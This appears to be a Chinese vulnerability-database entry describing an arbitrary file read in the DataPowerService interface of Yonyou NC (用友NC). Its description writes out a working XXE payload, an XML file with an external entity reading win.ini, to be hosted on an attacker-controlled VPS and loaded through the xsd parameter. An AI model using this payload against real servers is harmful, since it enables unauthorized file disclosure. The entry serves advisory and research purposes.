---
title: 用友NC DataPowerService接口存在任意文件读取
cve: ''
severity: 高危
type: 任意文件读取
vendor: 用友
product: 用友NC
published: '2024-02-27'
poc: Not yet public
language: ''
source: ''
biupoc_url: https://poc.biu.life/ti/yPTHI1KuJoYHyjZGS3vL2HHTykojdc3gdhsVoNRMtFTc-xLL-HHnhQDzanRv5G5VkS0tNNu5OIysUForRu8UaSa-J9LlXwM6S8kiAku_fA3JjA
references:
- https://www.ddpoc.com/DVB-2024-6273.html
---

# 用友NC DataPowerService接口存在任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yPTHI1KuJoYHyjZGS3vL2HHTykojdc3gdhsVoNRMtFTc-xLL-HHnhQDzanRv5G5VkS0tNNu5OIysUForRu8UaSa-J9LlXwM6S8kiAku_fA3JjA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：用友NC
- **收录日期**：2024-02-27
- **PoC 状态**：Not yet public

## 描述

用友NCDataPowerService接口存在任意文件读取,备注需要：需要VPS上建立对应操作系统的xml文件，然后开启http服务。xml文件为：<?xmlversion="1.0"?><!DOCTYPE test [<!ENTITY name SYSTEM"file:///c://windows/win.ini">]><user><username>&name;</username><password>1</password></user>，然后在路径中xsd=VPS上建立的文件，则能达到任意文件读取

## PoC

> 该条目在 BiuPoC 上暂无公开 PoC。


## 参考链接

- https://www.ddpoc.com/DVB-2024-6273.html
